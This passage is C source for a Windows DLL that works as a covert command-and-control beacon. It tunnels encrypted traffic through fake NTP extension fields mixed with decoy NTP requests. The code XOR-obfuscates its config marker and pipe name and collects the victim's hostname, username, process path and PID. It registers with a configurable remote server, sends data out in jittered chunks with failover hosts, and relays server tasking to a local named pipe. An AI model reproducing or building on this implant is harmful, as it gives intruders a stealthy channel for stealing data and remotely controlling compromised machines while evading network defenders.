#define MAX_AEAD_PAYLOAD  (MAX_EXT_BODY - SESSION_TOKEN_LEN - AEAD_NONCE_SIZE - 2 - 1 - AEAD_TAG_SIZE)
#define MAX_CHUNK_DATA    (MAX_AEAD_PAYLOAD - CHUNK_HDR_SIZE)
#define CHUNK_THRESHOLD   MAX_AEAD_PAYLOAD

#define MSG_REGISTER   0x00
#define MSG_DATA_UP    0x01
#define MSG_DATA_DOWN  0x02
#define MSG_HEARTBEAT  0x03
#define MSG_ACK        0x04
#define MSG_CHUNK_START 0x05
#define MSG_CHUNK       0x06
#define MSG_CHUNK_END   0x07

#define MAX_HOSTS 8
#define MAX_HOST_LEN 128

typedef struct {
    char host[MAX_HOST_LEN];
    int port;
    uint8_t psk[64];
    uint32_t psk_len;
    int sleep_ms;
    int sleep_random_ms;
    int extension_ratio;
    char alt_hosts[MAX_HOSTS][MAX_HOST_LEN];
    int num_hosts;
    int current_host;
    int consecutive_failures;
} ntp_config_t;

static void derive_key(const uint8_t *psk, uint32_t psk_len, uint32_t token, uint8_t key[32]) {
    uint32_t buf_sz = psk_len + 4;
    uint8_t *buf = (uint8_t*)malloc(buf_sz);
    if (!buf) return;
    memcpy(buf, psk, psk_len);
    buf[psk_len]   = token & 0xff;
    buf[psk_len+1] = (token>>8) & 0xff;
    buf[psk_len+2] = (token>>16) & 0xff;
    buf[psk_len+3] = (token>>24) & 0xff;
    sha256(buf, buf_sz, key);
    free(buf);
}

static void xor_crypt(uint8_t *data, size_t len, const uint8_t key[32]) {
    for (size_t i = 0; i < len; i++) data[i] ^= key[i % 32];
}

static uint64_t current_ntp_timestamp(void) {
    FILETIME ft;
    GetSystemTimeAsFileTime(&ft);
    uint64_t uli = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t epoch1900 = uli - 94354848000000000ULL;
    uint64_t sec = epoch1900 / 10000000ULL;
    uint64_t frac = (epoch1900 % 10000000ULL) * 429;
    return (sec << 32) | (frac & 0xFFFFFFFFULL);
}

static void build_ntp_header(uint8_t buf[NTP_HEADER_SIZE]) {
    memset(buf, 0, NTP_HEADER_SIZE);
    buf[0] = (0 << 6) | (4 << 3) | 3;
    buf[2] = 6;
    buf[3] = 0xEC;
    uint64_t ts = current_ntp_timestamp();
    for (int i = 0; i < 8; i++) buf[40+i] = (ts >> (56 - i*8)) & 0xff;
}

/* -- Config parser -- */

static int parse_config(const uint8_t *cfg, uint32_t cfg_len, ntp_config_t *out) {
    memset(out, 0, sizeof(*out));
    out->port = 123;
    out->sleep_ms = 5000;
    out->sleep_random_ms = 5000;
    out->extension_ratio = 40;

    static const uint8_t cfg_mk_enc[8] = {0xE4,0xFE,0xFA,0xE9,0xEC,0xED,0xAA,0xAA};
    uint8_t cfg_mk[8];
    for (int k = 0; k < 8; k++) cfg_mk[k] = cfg_mk_enc[k] ^ 0xAA;

    int found = 0;
    uint32_t pos = 0;
    for (uint32_t i = 0; i + 8 <= cfg_len; i++) {
        if (memcmp(cfg + i, cfg_mk, 8) == 0) { pos = i + 8; found = 1; break; }
    }
    if (!found || pos + 5 > cfg_len) return -1;
    pos++;
    uint32_t plen;
    memcpy(&plen, cfg + pos, 4); pos += 4;
    uint32_t end = pos + plen;
    if (end > cfg_len) end = cfg_len;
    while (pos + 5 <= end) {
        uint8_t t = cfg[pos++];
        uint32_t l;
        memcpy(&l, cfg + pos, 4); pos += 4;
        if (pos + l > end) break;
        switch (t) {
            case 0x01:
                if (l < sizeof(out->host)) { memcpy(out->host, cfg+pos, l); out->host[l] = 0; }
                break;
            case 0x02:
                if (l == 4) memcpy(&out->port, cfg+pos, 4);
                break;
            case 0x03:
                if (l <= sizeof(out->psk)) { memcpy(out->psk, cfg+pos, l); out->psk_len = l; }
                break;
            case 0x04:
                if (l == 4) memcpy(&out->sleep_ms, cfg+pos, 4);
                break;
            case 0x05:
                if (l == 4) memcpy(&out->sleep_random_ms, cfg+pos, 4);
                break;
            case 0x06:
                if (l == 4) memcpy(&out->extension_ratio, cfg+pos, 4);
                break;
            case 0x07: {
                uint32_t spos = 0;
                while (spos < l && out->num_hosts < MAX_HOSTS - 1) {
                    uint32_t sstart = spos;
                    while (spos < l && cfg[pos + spos] != ',') spos++;
                    uint32_t hlen = spos - sstart;
                    if (hlen > 0 && hlen < MAX_HOST_LEN) {
                        memcpy(out->alt_hosts[out->num_hosts], cfg + pos + sstart, hlen);
                        out->alt_hosts[out->num_hosts][hlen] = 0;
                        out->num_hosts++;
                    }
                    if (spos < l) spos++;
                }
                break;
            }
        }
        pos += l;
    }
    if (out->host[0] != '\0' && out->num_hosts > 0) {
        for (int i = out->num_hosts; i > 0; i--)
            memcpy(out->alt_hosts[i], out->alt_hosts[i-1], MAX_HOST_LEN);
        memcpy(out->alt_hosts[0], out->host, MAX_HOST_LEN);
        out->num_hosts++;
    } else if (out->host[0] != '\0') {
        memcpy(out->alt_hosts[0], out->host, MAX_HOST_LEN);
        out->num_hosts = 1;
    }
    out->current_host = 0;
    out->consecutive_failures = 0;
    return (out->host[0] != '\0') ? 0 : -1;
}

/* -- TLV child finder (for NTP payload parsing) -- */

static const uint8_t *find_tlv_child(const uint8_t *data, uint32_t data_len,
                                      uint8_t child_type, uint32_t *child_len) {
    uint32_t off = 0;
    while (off + 5 <= data_len) {
        uint8_t t = data[off];
        uint32_t len;
        memcpy(&len, data + off + 1, 4);
        off += 5;
        if (off + len > data_len) break;
        if (t == child_type) {
            *child_len = len;
            return data + off;
        }
        off += len;
    }
    return NULL;
}

/* -- Metadata gathering -- */

static int gather_metadata(uint8_t **out_meta, uint32_t *out_len) {
    char hostname[64]; DWORD hlen = sizeof(hostname);
    char username[64]; DWORD ulen = sizeof(username);
    char procpath[260]; DWORD plen;

    memset(hostname, 0, sizeof(hostname));
    memset(username, 0, sizeof(username));
    memset(procpath, 0, sizeof(procpath));

    if (!GetComputerNameA(hostname, &hlen)) { hostname[0]='?'; hlen=1; }
    if (!GetUserNameA(username, &ulen)) { username[0]='?'; ulen=1; }
    else { ulen--; }
    plen = GetModuleFileNameA(NULL, procpath, sizeof(procpath));
    if (plen == 0) { procpath[0]='?'; plen=1; }

    DWORD pid = GetCurrentProcessId();

    const char os_str[] = "Windows";
    uint32_t os_len = 7;
    const char arch_str[] = "x86";
    uint32_t arch_len = 3;

    uint8_t guid[16];
    sc_random_bytes(guid, 16);

    uint32_t children_len = 0;
    children_len += 5 + hlen;
    children_len += 5 + ulen;
    children_len += 5 + os_len;
    children_len += 5 + arch_len;
    children_len += 5 + 4;
    children_len += 5 + 16;
    children_len += 5 + plen;

    uint32_t total = 5 + children_len;
    uint8_t *meta = (uint8_t *)malloc(total);
    if (!meta) return -1;

    uint32_t off = 0;
    meta[off++] = 0xB0;
    memcpy(meta + off, &children_len, 4); off += 4;

    meta[off++] = 0x31; memcpy(meta+off, &hlen, 4); off += 4;
    memcpy(meta+off, hostname, hlen); off += hlen;

    meta[off++] = 0x32; memcpy(meta+off, &ulen, 4); off += 4;
    memcpy(meta+off, username, ulen); off += ulen;

    meta[off++] = 0x33; memcpy(meta+off, &os_len, 4); off += 4;
    memcpy(meta+off, os_str, os_len); off += os_len;

    meta[off++] = 0x34; memcpy(meta+off, &arch_len, 4); off += 4;
    memcpy(meta+off, arch_str, arch_len); off += arch_len;

    uint32_t pid_len = 4;
    meta[off++] = 0x35; memcpy(meta+off, &pid_len, 4); off += 4;
    memcpy(meta+off, &pid, 4); off += 4;

    uint32_t guid_len = 16;
    meta[off++] = 0x37; memcpy(meta+off, &guid_len, 4); off += 4;
    memcpy(meta+off, guid, 16); off += 16;

    meta[off++] = 0x39; memcpy(meta+off, &plen, 4); off += 4;
    memcpy(meta+off, procpath, plen); off += plen;

    *out_meta = meta;
    *out_len = off;
    return 0;
}

/* -- Host failover -- */

static void failover_next(ntp_config_t *cfg, struct sockaddr_in *srv) {
    if (cfg->num_hosts <= 1) return;
    cfg->current_host = (cfg->current_host + 1) % cfg->num_hosts;
    srv->sin_addr.s_addr = inet_addr(cfg->alt_hosts[cfg->current_host]);
}

/* -- NTP context -- */

typedef struct {
    SOCKET sock;
    struct sockaddr_in *srv;
    ntp_config_t *cfg;
    uint32_t session_token;
    uint8_t shared_secret[32];
    int has_shared_secret;
    uint64_t nonce_counter;
} ntp_ctx_t;

/* -- NTP send/receive -- */

static int ntp_send_plain(ntp_ctx_t *ctx) {
    uint8_t pkt[NTP_HEADER_SIZE];
    build_ntp_header(pkt);
    sendto(ctx->sock, (const char*)pkt, NTP_HEADER_SIZE, 0,
           (struct sockaddr*)ctx->srv, sizeof(struct sockaddr_in));

    uint8_t recv_buf[512];
    struct sockaddr_in from;
    int from_len = sizeof(from);
    int r = recvfrom(ctx->sock, (char*)recv_buf, sizeof(recv_buf), 0,
                     (struct sockaddr*)&from, &from_len);
    if (r <= 0) {
        ctx->cfg->consecutive_failures++;
        if (ctx->cfg->consecutive_failures >= 3 && ctx->cfg->num_hosts > 1)
            failover_next(ctx->cfg, ctx->srv);
    } else {
        ctx->cfg->consecutive_failures = 0;
    }
    return 0;
}

static uint8_t *ntp_send_ext(ntp_ctx_t *ctx, uint8_t msg_type,
                              const uint8_t *payload, uint32_t payload_len,
                              uint8_t *out_rtype, int *out_rplen) {
    uint8_t *ext_body = NULL;
    uint32_t ext_body_len = 0;

    if (ctx->has_shared_secret) {
        uint32_t pt_len = 1 + payload_len;
        uint8_t *plaintext = (uint8_t*)malloc(pt_len + 1);
        if (!plaintext) return NULL;
        plaintext[0] = msg_type;
        if (payload && payload_len > 0) memcpy(plaintext + 1, payload, payload_len);

        uint8_t nonce[AEAD_NONCE_SIZE];
        memset(nonce, 0, AEAD_NONCE_SIZE);
        for (int i = 0; i < 8; i++) nonce[i] = (uint8_t)(ctx->nonce_counter >> (i*8));
        ctx->nonce_counter += 2;

        uint8_t aad[4];
        aad[0] = ctx->session_token & 0xff;
        aad[1] = (ctx->session_token >> 8) & 0xff;
        aad[2] = (ctx->session_token >> 16) & 0xff;
        aad[3] = (ctx->session_token >> 24) & 0xff;

        uint32_t ct_len = pt_len;
        uint8_t *ciphertext = (uint8_t*)malloc(ct_len + 1);
        uint8_t tag[AEAD_TAG_SIZE];
        if (!ciphertext) { free(plaintext); return NULL; }

        xchacha20_poly1305_encrypt(ctx->shared_secret, nonce, aad, 4,
                                    plaintext, pt_len, ciphertext, tag);
        free(plaintext);

        uint16_t aead_data_len = (uint16_t)(ct_len + AEAD_TAG_SIZE);
        ext_body_len = SESSION_TOKEN_LEN + AEAD_NONCE_SIZE + 2 + ct_len + AEAD_TAG_SIZE;
        ext_body = (uint8_t*)malloc(ext_body_len);
        if (!ext_body) { free(ciphertext); return NULL; }

        memcpy(ext_body, aad, 4);
        memcpy(ext_body + 4, nonce, AEAD_NONCE_SIZE);
        ext_body[28] = aead_data_len & 0xff;
        ext_body[29] = (aead_data_len >> 8) & 0xff;
        memcpy(ext_body + 30, ciphertext, ct_len);
        memcpy(ext_body + 30 + ct_len, tag, AEAD_TAG_SIZE);
        free(ciphertext);
    } else {
        uint32_t enc_len = payload_len;
        uint8_t *encrypted = NULL;
        if (payload && payload_len > 0) {
            encrypted = (uint8_t*)malloc(payload_len);
            if (encrypted) {
                memcpy(encrypted, payload, payload_len);
                uint8_t key[32];
                derive_key(ctx->cfg->psk, ctx->cfg->psk_len, ctx->session_token, key);
                xor_crypt(encrypted, payload_len, key);
            }
        }

        ext_body_len = SESSION_TOKEN_LEN + 1 + enc_len;
        ext_body = (uint8_t*)malloc(ext_body_len + 1);
        if (!ext_body) { if (encrypted) free(encrypted); return NULL; }

        ext_body[0] = ctx->session_token & 0xff;
        ext_body[1] = (ctx->session_token >> 8) & 0xff;
        ext_body[2] = (ctx->session_token >> 16) & 0xff;
        ext_body[3] = (ctx->session_token >> 24) & 0xff;
        ext_body[4] = msg_type;
        if (encrypted && enc_len > 0) memcpy(ext_body + 5, encrypted, enc_len);
        if (encrypted) free(encrypted);
    }

    int padded = (ext_body_len + 4 + 3) & ~3;
    if (padded < 28) padded = 28;

    uint8_t *pkt = (uint8_t*)malloc(NTP_HEADER_SIZE + padded);
    if (!pkt) { free(ext_body); return NULL; }

    build_ntp_header(pkt);
    uint8_t *ext = pkt + NTP_HEADER_SIZE;
    memset(ext, 0, padded);
    ext[0] = (EXT_TYPE_NTS >> 8) & 0xff;
    ext[1] = EXT_TYPE_NTS & 0xff;
    ext[2] = (padded >> 8) & 0xff;
    ext[3] = padded & 0xff;
    memcpy(ext + 4, ext_body, ext_body_len);

    uint32_t pkt_len = NTP_HEADER_SIZE + padded;
    sendto(ctx->sock, (const char*)pkt, pkt_len, 0,
           (struct sockaddr*)ctx->srv, sizeof(struct sockaddr_in));
    free(pkt);
    free(ext_body);

    uint8_t recv_buf[2048];
    struct sockaddr_in from;
    int from_len = sizeof(from);
    int received = recvfrom(ctx->sock, (char*)recv_buf, sizeof(recv_buf), 0,
                            (struct sockaddr*)&from, &from_len);

    if (out_rtype) *out_rtype = 0;
    if (out_rplen) *out_rplen = 0;

    if (received <= NTP_HEADER_SIZE + 8) {
        ctx->cfg->consecutive_failures++;
        if (ctx->cfg->consecutive_failures >= 3 && ctx->cfg->num_hosts > 1)
            failover_next(ctx->cfg, ctx->srv);
        return NULL;
    }
    ctx->cfg->consecutive_failures = 0;

    uint8_t *rext = recv_buf + NTP_HEADER_SIZE;
    uint16_t etype = ((uint16_t)rext[0] << 8) | rext[1];
    uint16_t flen = ((uint16_t)rext[2] << 8) | rext[3];
    if (etype != EXT_TYPE_NTS || flen < 9 || flen > (uint16_t)(received - NTP_HEADER_SIZE))
        return NULL;

    uint8_t *rbody = rext + 4;
    int rbody_len = flen - 4;

    if (ctx->has_shared_secret && rbody_len >= (int)(SESSION_TOKEN_LEN + AEAD_NONCE_SIZE + 2 + 1 + AEAD_TAG_SIZE)) {
        uint8_t *rnonce = rbody + SESSION_TOKEN_LEN;
        uint16_t aead_len = (uint16_t)rbody[28] | ((uint16_t)rbody[29] << 8);
        uint8_t *rct = rbody + SESSION_TOKEN_LEN + AEAD_NONCE_SIZE + 2;
        int rct_len = aead_len - AEAD_TAG_SIZE;
        uint8_t *rtag = rct + rct_len;

        if (rct_len < 1) return NULL;

        uint8_t aad[4];
        memcpy(aad, rbody, 4);

        uint8_t *rplain = (uint8_t*)malloc(rct_len);
        if (!rplain) return NULL;

        if (xchacha20_poly1305_decrypt(ctx->shared_secret, rnonce, aad, 4,
                                        rct, rct_len, rtag, rplain) != 0) {
            free(rplain);
            return NULL;
        }

        uint8_t rtype = rplain[0];
        int rplen = rct_len - 1;
        if (out_rtype) *out_rtype = rtype;
        if (rplen > 0) {
            uint8_t *rpayload = (uint8_t*)malloc(rplen);
            if (rpayload) {
                memcpy(rpayload, rplain + 1, rplen);
                free(rplain);
                if (out_rplen) *out_rplen = rplen;
                return rpayload;
            }
        }
        free(rplain);
        return NULL;
    } else {
        uint8_t rtype = rbody[4];
        int rplen = rbody_len - 5;
        if (out_rtype) *out_rtype = rtype;
        if (rplen > 0) {
            uint8_t *rpayload = (uint8_t*)malloc(rplen);
            if (rpayload) {
                memcpy(rpayload, rbody + 5, rplen);
                uint8_t rkey[32];
                derive_key(ctx->cfg->psk, ctx->cfg->psk_len, ctx->session_token, rkey);
                xor_crypt(rpayload, rplen, rkey);
                if (out_rplen) *out_rplen = rplen;
                return rpayload;
            }
        }
        return NULL;
    }
}

/* -- Chunk assembly and send -- */

#define CHUNK_ASSEMBLY_MAX 131072
typedef struct {
    uint8_t *buf;
    uint32_t len;
    uint8_t orig_type;
    int active;
} chunk_state_t;

static void handle_server_response(pipe_ctx_t *pctx, int *registered,
                                    uint8_t rtype, int rplen, uint8_t *resp,
                                    chunk_state_t *cs);

static int ntp_send_chunked(ntp_ctx_t *ctx, uint8_t orig_msg_type,
                             const uint8_t *data, uint32_t data_len,
                             int *out_registered,
                             pipe_ctx_t *pctx, chunk_state_t *cs) {
    uint16_t chunk_id;
    sc_random_bytes((uint8_t*)&chunk_id, 2);

    uint32_t offset = 0;
    uint16_t seq_no = 0;
    while (offset < data_len) {
        uint32_t remaining = data_len - offset;
        uint32_t chunk_data_len = remaining > MAX_CHUNK_DATA ? MAX_CHUNK_DATA : remaining;
        int is_last = (offset + chunk_data_len >= data_len);
        int is_first = (seq_no == 0);

        uint32_t chunk_payload_len = CHUNK_HDR_SIZE + chunk_data_len;
        uint8_t *chunk_payload = (uint8_t*)malloc(chunk_payload_len);
        if (!chunk_payload) return -1;

        chunk_payload[0] = (chunk_id >> 8) & 0xff;
        chunk_payload[1] = chunk_id & 0xff;
        chunk_payload[2] = (seq_no >> 8) & 0xff;
        chunk_payload[3] = seq_no & 0xff;
        chunk_payload[4] = orig_msg_type;
        chunk_payload[5] = (chunk_data_len >> 8) & 0xff;
        chunk_payload[6] = chunk_data_len & 0xff;
        memcpy(chunk_payload + CHUNK_HDR_SIZE, data + offset, chunk_data_len);

        uint8_t chunk_type;
        if (is_first) chunk_type = MSG_CHUNK_START;
        else if (is_last) chunk_type = MSG_CHUNK_END;
        else chunk_type = MSG_CHUNK;

        uint8_t rtype = 0;
        int rplen = 0;
        uint8_t *resp = ntp_send_ext(ctx, chunk_type, chunk_payload, chunk_payload_len,
                                      &rtype, &rplen);

        free(chunk_payload);

        if (rtype == MSG_ACK && out_registered && !*out_registered) {
            *out_registered = 1;
        }
        if (is_last && pctx && cs) {
            handle_server_response(pctx, out_registered, rtype, rplen, resp, cs);
        }
        if (resp) free(resp);

        offset += chunk_data_len;
        seq_no++;

        if (!is_last && (seq_no % 2 == 0)) {
            ntp_send_plain(ctx);
            Sleep(50 + (seq_no * 17) % 150);
        } else {
            Sleep(20 + (seq_no * 13) % 80);
        }
    }
    return 0;
}

/* -- Chunk reassembly for server→agent direction -- */

static void handle_server_response(pipe_ctx_t *pctx, int *registered,
                                    uint8_t rtype, int rplen, uint8_t *resp,
                                    chunk_state_t *cs) {
    if (rtype == MSG_ACK && !*registered) *registered = 1;

    if (rtype == MSG_DATA_DOWN && rplen > 0 && resp) {
        if (!*registered) *registered = 1;
        pipe_deliver_server_data(pctx, resp, rplen);
        return;
    }

    if (rtype == MSG_CHUNK_START && rplen >= CHUNK_HDR_SIZE && resp) {
        uint16_t data_len = ((uint16_t)resp[5] << 8) | resp[6];
        uint32_t actual = data_len;
        if ((int)(CHUNK_HDR_SIZE + actual) > rplen) actual = rplen - CHUNK_HDR_SIZE;
        cs->orig_type = resp[4];
        cs->len = 0;
        cs->active = 1;
        if (cs->buf && actual > 0) {
            memcpy(cs->buf, resp + CHUNK_HDR_SIZE, actual);
            cs->len = actual;
        }
        if (!*registered) *registered = 1;
        return;
    }

    if ((rtype == MSG_CHUNK || rtype == MSG_CHUNK_END)
        && rplen >= CHUNK_HDR_SIZE && resp && cs->active && cs->buf) {
        uint16_t data_len = ((uint16_t)resp[5] << 8) | resp[6];
        uint32_t actual = data_len;
        if ((int)(CHUNK_HDR_SIZE + actual) > rplen) actual = rplen - CHUNK_HDR_SIZE;
        if (cs->len + actual <= CHUNK_ASSEMBLY_MAX && actual > 0) {
            memcpy(cs->buf + cs->len, resp + CHUNK_HDR_SIZE, actual);
            cs->len += actual;
        }

        if (rtype == MSG_CHUNK_END) {
            if (cs->orig_type == MSG_DATA_DOWN && cs->len > 0) {
                pipe_deliver_server_data(pctx, cs->buf, cs->len);
            }
            cs->len = 0;
            cs->active = 0;
        }
        if (!*registered) *registered = 1;
    }
}

/* -- NTP beacon loop -- */

static void ntp_loop(pipe_ctx_t *pctx, ntp_config_t *cfg) {
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return;

    SOCKET sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) return;

    struct sockaddr_in srv;
    memset(&srv, 0, sizeof(srv));
    srv.sin_family = AF_INET;
    srv.sin_port = htons((uint16_t)cfg->port);
    srv.sin_addr.s_addr = inet_addr(cfg->alt_hosts[0]);

    DWORD timeout = 10000;
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, (const char*)&timeout, sizeof(timeout));

    uint32_t session_token;
    sc_random_bytes((uint8_t*)&session_token, 4);
    int registered = 0;
    int cycle = 0;

    ntp_ctx_t ctx;
    ctx.sock = sock;
    ctx.srv = &srv;
    ctx.cfg = cfg;
    ctx.session_token = session_token;
    ctx.has_shared_secret = 0;
    ctx.nonce_counter = 0;
    memset(ctx.shared_secret, 0, 32);

    chunk_state_t cs;
    cs.buf = (uint8_t*)malloc(CHUNK_ASSEMBLY_MAX);
    cs.len = 0;
    cs.orig_type = 0;
    cs.active = 0;

    uint8_t agent_priv[32], agent_pub[32];
    sc_random_bytes(agent_priv, 32);
    x25519_scalarmult_base(agent_pub, agent_priv);

    uint8_t *native_meta = NULL; uint32_t native_meta_len = 0;
    pipe_request_metadata_timed(pctx, &native_meta, &native_meta_len, 10000);


    { uint8_t *ka=NULL; uint32_t kl=0; pipe_request_result(pctx, &ka, &kl); if(ka) free(ka); }

    uint8_t *self_meta = NULL; uint32_t self_meta_len = 0;
    if (!native_meta || native_meta_len == 0) {
        gather_metadata(&self_meta, &self_meta_len);
    }

    uint8_t *cached_meta = native_meta;
    uint32_t cached_meta_len = native_meta_len;

    while (1) {
        uint8_t *data_out = NULL; uint32_t data_out_len = 0;
        if (pipe_request_result(pctx, &data_out, &data_out_len) != 0) break;

        uint8_t *metadata = NULL; uint32_t meta_len = 0;
        if (cached_meta && cached_meta_len > 0) {
            meta_len = cached_meta_len;
            metadata = (uint8_t*)malloc(meta_len);
            if (metadata) memcpy(metadata, cached_meta, meta_len);
        }

        uint8_t *payload = NULL;
        uint32_t payload_len = 0;
        uint8_t msg_type;

        if (!registered && metadata && meta_len > 0) {
            msg_type = MSG_REGISTER;
            payload_len = 32 + meta_len;
            payload = (uint8_t*)malloc(payload_len);
            if (payload) {
                memcpy(payload, agent_pub, 32);
                memcpy(payload + 32, metadata, meta_len);
            }
        } else if (!registered && self_meta) {
            msg_type = MSG_REGISTER;
            payload_len = 32 + self_meta_len;
            payload = (uint8_t*)malloc(payload_len);
            if (payload) {
                memcpy(payload, agent_pub, 32);
                memcpy(payload + 32, self_meta, self_meta_len);
            }
        } else if (data_out && data_out_len > 0) {
            msg_type = MSG_DATA_UP;
            payload_len = 4 + meta_len + data_out_len;
            payload = (uint8_t*)malloc(payload_len);
            if (payload) {
                memcpy(payload, &meta_len, 4);
                memcpy(payload+4, metadata, meta_len);
                memcpy(payload+4+meta_len, data_out, data_out_len);
            }
        } else {
            msg_type = MSG_HEARTBEAT;
            payload = NULL; payload_len = 0;
        }

        if (msg_type == MSG_HEARTBEAT) {
            int plain_threshold = 5 - ((cfg->extension_ratio * 5 + 50) / 100);
            if (cycle % 5 < plain_threshold) {
                ntp_send_plain(&ctx);
            } else {
                int burst;
                do {
                    uint8_t rtype = 0;
                    int rplen = 0;
                    uint8_t *resp = ntp_send_ext(&ctx, MSG_HEARTBEAT, NULL, 0, &rtype, &rplen);
                    handle_server_response(pctx, &registered, rtype, rplen, resp, &cs);
                    burst = (rtype == MSG_CHUNK_START || rtype == MSG_CHUNK);
                    if (resp) free(resp);
                    if (burst) Sleep(50);
                } while (burst);
            }
        } else if (payload && payload_len > CHUNK_THRESHOLD) {
            ntp_send_chunked(&ctx, msg_type, payload, payload_len, &registered, pctx, &cs);
        } else if (payload && payload_len > 0) {
            uint8_t rtype = 0;
            int rplen = 0;
            uint8_t *resp = ntp_send_ext(&ctx, msg_type, payload, payload_len, &rtype, &rplen);

            if (msg_type == MSG_REGISTER && rtype == MSG_ACK && rplen >= 32 && resp) {
                x25519_scalarmult(ctx.shared_secret, agent_priv, resp);
                ctx.has_shared_secret = 1;
                ctx.nonce_counter = 0;
                registered = 1;
            } else {
                handle_server_response(pctx, &registered, rtype, rplen, resp, &cs);
            }
            if (resp) free(resp);
        }

        if ((msg_type == MSG_DATA_UP || msg_type == MSG_REGISTER) && payload)
            free(payload);
        if (metadata) { free(metadata); metadata = NULL; }
        if (data_out) { free(data_out); data_out = NULL; }

        {
            int consec_empty = 0;
            for (int rpoll = 0; rpoll < 10; rpoll++) {
                Sleep(300);
                uint8_t *extra_data = NULL; uint32_t extra_len = 0;
                if (pipe_request_result(pctx, &extra_data, &extra_len) != 0) goto loop_exit;

                if (extra_data && extra_len > 0) {
                    consec_empty = 0;
                    uint32_t up_len = 4 + cached_meta_len + extra_len;
                    uint8_t *up_buf = (uint8_t*)malloc(up_len);
                    if (up_buf) {
                        memcpy(up_buf, &cached_meta_len, 4);
                        if (cached_meta) memcpy(up_buf+4, cached_meta, cached_meta_len);
                        memcpy(up_buf+4+cached_meta_len, extra_data, extra_len);

                        if (up_len > CHUNK_THRESHOLD) {
                            ntp_send_chunked(&ctx, MSG_DATA_UP, up_buf, up_len, &registered, pctx, &cs);
                        } else {
                            uint8_t rt2 = 0; int rp2 = 0;
                            uint8_t *rsp2 = ntp_send_ext(&ctx, MSG_DATA_UP, up_buf, up_len, &rt2, &rp2);
                            handle_server_response(pctx, &registered, rt2, rp2, rsp2, &cs);
                            if (rsp2) free(rsp2);
                        }
                        free(up_buf);
                    }
                    free(extra_data);
                    continue;
                }

                if (extra_data) free(extra_data);
                consec_empty++;
                if (consec_empty >= 4) break;
            }
        }

        uint32_t sleep_ms = cfg->sleep_ms;
        if (cfg->sleep_random_ms > 0) {
            uint32_t rand_val;
            sc_random_bytes((uint8_t*)&rand_val, 4);
            sleep_ms += rand_val % cfg->sleep_random_ms;
        }
        Sleep(sleep_ms);
        cycle++;
    }

loop_exit:
    if (cs.buf) free(cs.buf);
    if (native_meta) free(native_meta);
    if (self_meta) free(self_meta);
    closesocket(sock);
    WSACleanup();
}

/* ================================================================
 * DLL Entry Points
 * ================================================================ */

static char pipe_name_buf[64] = {
    '\xE4','\xFE','\xFA','\xF5','\xFA','\xE3','\xFA','\xEF',
    '\xF5','\xE4','\xEB','\xE7','\xEF','\xF5','\xE7','\xEB',
    '\xF8','\xE1','\xEF','\xF8','\xF5','\xF8','\xEF','\xFA',
    '\xE6','\xEB','\xE9','\xEF','\xF5','\xE7','\xEF','\xF5',
    '\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A',
    '\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A',
    '\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A','\x9A',
    '\x9A','\x9A','\x9A','\x9A','\xAA','\xAA','\xAA','\xAA'
};

__declspec(dllexport) void __stdcall start(void) {
    for (int xi = 0; xi < 64; xi++) pipe_name_buf[xi] ^= 0xAA;

    pipe_ctx_t pipe;
    if (pipe_connect(&pipe, pipe_name_buf, 10000) != 0) {
        for (int retry = 0; retry < 10; retry++) {
            Sleep(500);
            if (pipe_connect(&pipe, pipe_name_buf, 5000) == 0)
                goto pipe_ok;
        }
        return;
    }
pipe_ok:

    {
        uint8_t *config_data = NULL;
        uint32_t config_len = 0;
        if (pipe_read_initial_config(&pipe, &config_data, &config_len) != 0) {
            pipe_close(&pipe);
            return;
        }

        uint32_t config_seq_id = 0;
        if (config_len > 5) {
            uint32_t parent_len;
            memcpy(&parent_len, config_data + 1, 4);
            if (parent_len + 5 <= config_len) {
                uint32_t seq_len = 0;
                const uint8_t *seq_ptr = find_tlv_child(config_data + 5, parent_len, 0x02, &seq_len);
                if (seq_ptr && seq_len >= 4)
                    memcpy(&config_seq_id, seq_ptr, 4);
            }
        }

        ntp_config_t config;
        if (parse_config(config_data, config_len, &config) != 0) {
            if (config_data) free(config_data);
            pipe_close(&pipe);
            return;
        }
        if (config_data) free(config_data);

        /* Send config ACK */
        {
            uint8_t resp_children[32];
            uint32_t roff = 0;
            uint8_t not_request = 0x00;
            resp_children[roff++] = 0x01;
            uint32_t one = 1; memcpy(resp_children + roff, &one, 4); roff += 4;
            resp_children[roff++] = not_request;
            resp_children[roff++] = 0x02;
            uint32_t four = 4; memcpy(resp_children + roff, &four, 4); roff += 4;
            memcpy(resp_children + roff, &config_seq_id, 4); roff += 4;
            resp_children[roff++] = 0x03;
            memcpy(resp_children + roff, &one, 4); roff += 4;
            uint8_t success = 0x01;
            resp_children[roff++] = success;

            uint8_t resp_msg[64];
            resp_msg[0] = 0x20;
            memcpy(resp_msg + 1, &roff, 4);
            memcpy(resp_msg + 5, resp_children, roff);
            uint32_t resp_len = 5 + roff;
            pipe_write_msg(&pipe, resp_msg, resp_len);
        }

        /* Keepalive */
        {
            uint8_t *ka = NULL; uint32_t kal = 0;
            pipe_request_result(&pipe, &ka, &kal);
            if (ka) free(ka);
        }

        ntp_loop(&pipe, &config);
        pipe_close(&pipe);
    }
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    (void)hinstDLL; (void)fdwReason; (void)lpvReserved;
    return TRUE;
}
